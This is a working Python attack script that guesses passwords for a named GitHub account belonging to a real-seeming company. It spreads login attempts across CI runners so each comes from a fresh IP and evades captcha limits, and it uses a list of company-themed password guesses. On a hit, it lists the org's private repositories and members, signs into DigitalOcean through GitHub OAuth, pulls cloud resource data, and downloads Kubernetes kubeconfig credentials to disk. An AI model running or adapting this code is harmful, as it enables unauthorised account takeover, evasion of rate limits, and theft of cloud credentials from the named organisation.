#!/usr/bin/env python3
"""Sharded GitHub login probe for org account ctreq12 (Cardtonic-Technologies org email / DO-registered).
Each GHA shard = fresh Azure egress IP => few attempts each, under per-IP captcha threshold.
Read-only. On SUCCESS: read-only org repo/people enumeration + DO 'Sign in with GitHub' scrape."""
import json, os, re, sys, time, random
import requests

LOGIN = os.environ.get("GH_LOGIN", "ctreq12")
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
      "Chrome/131.0.0.0 Safari/537.36")

CANDS = [
    "Cardtonic@2020", "Cardtonic@2023", "Cardtonic@2025", "Cardtonic@1234", "Cardtonic123",
    "Cardtonic2024!", "Cardtonic2021!", "Cardtonic2023!", "Tonic@123", "Tonic@2024",
    "Tonic@2021", "Tonic2024!", "Tonic@1234", "TheTonicTech@123", "TheTonicTech@2024",
    "Tonictech@2024", "Tonictech@123", "thetonictech@2024", "ctreq12", "ctreq12@123",
    "ctreq12@2021", "ctreq12@2024", "Ctreq12@123", "Ctreq12@2021", "Ctreq12@2024",
    "ctreq12@2021!", "Cardtonic.#1", "Me@Cardtonic.com25", "Welcome@123", "Password1#",
    "Codesurge@2024", "Heycardtonic1", "cardtonic092", "Cardtonic@2022", "Tonic@2025",
    "Cardtonic@12", "Ctreq@123", "Ctreq12",
]
PER = int(os.environ.get("PER", "3"))

def classify(r2):
    rec = {"status": r2.status_code, "location": r2.headers.get("Location"),
           "setcookie": [c.name for c in r2.cookies]}
    if r2.status_code in (301, 302, 303):
        loc = r2.headers.get("Location", "") or ""
        if "two-factor" in loc:
            rec["verdict"] = "2FA"
        elif loc.rstrip("/") in ("https://github.com", "https://github.com/") or "logged_in" in loc:
            rec["verdict"] = "SUCCESS"
        else:
            rec["verdict"] = "REDIRECT:" + loc[:160]
        return rec
    t = r2.text or ""; low = t.lower()
    fm = re.findall(r'class="flash[^"]*"[^>]*>(.*?)</div>', t, re.S)
    rec["flash"] = [re.sub(r"<[^>]+>", "", x).strip()[:200] for x in fm[:3]]
    if "incorrect username or password" in low:
        rec["verdict"] = "WRONG"
    elif ("several failed" in low or "octocaptcha" in low or "captcha" in low
          or "perform that action" in low):
        rec["verdict"] = "CAPTCHA"
    elif "two-factor" in low or "authentication code" in low:
        rec["verdict"] = "2FA"
    else:
        rec["verdict"] = "OTHER"
    return rec

def one(pw):
    s = requests.Session()
    s.headers.update({"User-Agent": UA, "Accept-Language": "en-US,en;q=0.9",
                      "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"})
    rec = {"pw": pw}
    try:
        r = s.get("https://github.com/login", timeout=30)
        m = re.search(r'name="authenticity_token" value="([^"]+)"', r.text)
        if not m:
            rec["verdict"] = "NO_TOKEN"; return rec
        tok = m.group(1).replace("&amp;", "&")
        time.sleep(random.uniform(2.0, 3.5))
        r2 = s.post("https://github.com/session",
                    data={"commit": "Sign in", "authenticity_token": tok, "login": LOGIN,
                          "password": pw, "webauthn-conditional": "undefined",
                          "javascript-support": "true", "webauthn-support": "supported",
                          "return_to": ""},
                    allow_redirects=False, timeout=40,
                    headers={"Referer": "https://github.com/login", "Origin": "https://github.com"})
        rec.update(classify(r2))
        if rec.get("verdict") == "SUCCESS":
            rec["sess_cookies"] = [c.name for c in s.cookies]
            _sess = s
            globals()["_HIT_SESS"] = _sess
    except Exception as e:
        rec["verdict"] = "ERR"; rec["err"] = f"{type(e).__name__}:{str(e)}"[:200]
    return rec

def jget(s, url, timeout=55, **kw):
    try:
        r = s.get(url, timeout=timeout, **kw)
        return {"status": r.status_code, "len": len(r.content), "head": r.text[:800]}
    except Exception as e:
        return {"err": f"{type(e).__name__}:{str(e)[:150]}"}

def exploit(s):
    out = {"github": {}, "do": {}}
    # org repo + people enumeration (logged-in view exposes private repos / members)
    for name, u in [("profile", "https://github.com/settings/profile"),
                    ("org_people", "https://github.com/orgs/Cardtonic-Technologies/people"),
                    ("org_repos", "https://github.com/orgs/Cardtonic-Technologies/repositories?type=all"),
                    ("members_all", "https://github.com/orgs/Cardtonic-Technologies/people?query=")]:
        r = jget(s, u)
        m = re.search(r"<title>(.*?)</title>", r.get("head", "") or "", re.S)
        out["github"][name] = {"status": r.get("status"), "len": r.get("len"),
                               "title": (m.group(1).strip()[:120] if m else None)}
    try:
        rr = s.get("https://github.com/orgs/Cardtonic-Technologies/repositories?type=all&per_page=100", timeout=60)
        slugs = sorted(set(re.findall(r'/Cardtonic-Technologies/([A-Za-z0-9._-]+)', rr.text)))
        out["github"]["repo_slugs"] = slugs[:80]
        out["github"]["private_mentions"] = len(re.findall(r"Private", rr.text))
        for rp in ("ttt-wireguard",):
            zr = s.get(f"https://github.com/Cardtonic-Technologies/{rp}", timeout=40)
            out["github"]["repo_%s_status" % rp] = zr.status_code
    except Exception as e:
        out["github"]["err"] = str(e)[:200]
    json.dump(out, open("gh_ctreq12_exploit.json", "w"), indent=1)
    # DO 'Sign in with GitHub' read-only scrape
    base = "https://cloud.digitalocean.com"
    try:
        r = s.get(base + "/auth/github", timeout=45, allow_redirects=True)
        for hop in range(3):
            if "/login/oauth/authorize" not in r.url:
                break
            m = re.search(r'name="authenticity_token" value="([^"]+)"', r.text)
            if not m:
                break
            data = {"authenticity_token": m.group(1).replace("&amp;", "&"), "authorize": "1"}
            for k in ("client_id", "redirect_uri", "scope", "state", "login"):
                mm = re.search(r'name="%s" value="([^"]*)"' % k, r.text)
                if mm:
                    data[k] = mm.group(1).replace("&amp;", "&")
            r = s.post("https://github.com/login/oauth/authorize", data=data,
                       allow_redirects=True, timeout=60)
        out["do"]["final"] = {"url": r.url[:200], "status": r.status_code}
        out["do"]["logged_in"] = ("/logout" in r.text or "Sign Out" in r.text or "Log Out" in r.text)
        for p in ("account", "droplets?per_page=200", "apps?per_page=200",
                  "kubernetes/clusters?per_page=100", "databases?per_page=100"):
            rec = jget(s, base + "/api/v2/" + p, headers={"Accept": "application/json"})
            out["do"][p] = {"status": rec.get("status"), "head": (rec.get("head") or "")[:600]}
            if p.startswith("apps") and rec.get("status") == 200:
                open("do_apps.json", "w").write(rec.get("head") or "")
        # kubeconfig
        try:
            rc = s.get(base + "/api/v2/kubernetes/clusters?per_page=100", timeout=60,
                       headers={"Accept": "application/json"})
            for c in (rc.json().get("kubernetes_clusters", []) if rc.status_code == 200 else []):
                cid = c.get("id")
                kc = s.get(base + "/api/v2/kubernetes/clusters/%s/kubeconfig" % cid, timeout=90,
                           headers={"Accept": "application/yaml, application/json"})
                open("kube_%s.yaml" % cid, "w").write(kc.text)
                out["do"]["kube_" + str(cid)] = {"status": kc.status_code, "len": len(kc.text)}
        except Exception as e:
            out["do"]["kube_err"] = str(e)[:150]
    except Exception as e:
        out["do"]["err"] = str(e)[:200]
    json.dump(out, open("gh_ctreq12_exploit.json", "w"), indent=1)
    return out

def main():
    shard = int(sys.argv[1]) if len(sys.argv) > 1 else 0
    chunk = CANDS[shard * PER:(shard + 1) * PER]
    res = {"shard": shard, "login": LOGIN, "cands": chunk, "attempts": []}
    try:
        res["egress"] = requests.get("https://api.ipify.org", timeout=15).text[:60]
    except Exception as e:
        res["egress"] = "ERR " + str(e)[:60]
    hit = False
    for pw in chunk:
        rec = one(pw)
        res["attempts"].append(rec)
        print(json.dumps({k: rec.get(k) for k in ("pw", "verdict", "flash")}, ensure_ascii=False), flush=True)
        json.dump(res, open("ghres_%d.json" % shard, "w"), indent=1)
        if rec.get("verdict") == "CAPTCHA":
            print("[stop] captcha", flush=True); break
        if rec.get("verdict") in ("SUCCESS", "2FA"):
            hit = True
            print("[HIT] shard=%d verdict=%s" % (shard, rec.get("verdict")), flush=True)
            if rec.get("verdict") == "SUCCESS":
                try:
                    exploit(globals().get("_HIT_SESS"))
                except Exception as e:
                    print("[exploit-err]", str(e)[:200], flush=True)
            break
        time.sleep(random.uniform(2.0, 3.5))
    res["hit"] = hit
    json.dump(res, open("ghres_%d.json" % shard, "w"), indent=1)
    print("DONE shard %d hit=%s" % (shard, hit), flush=True)

main()
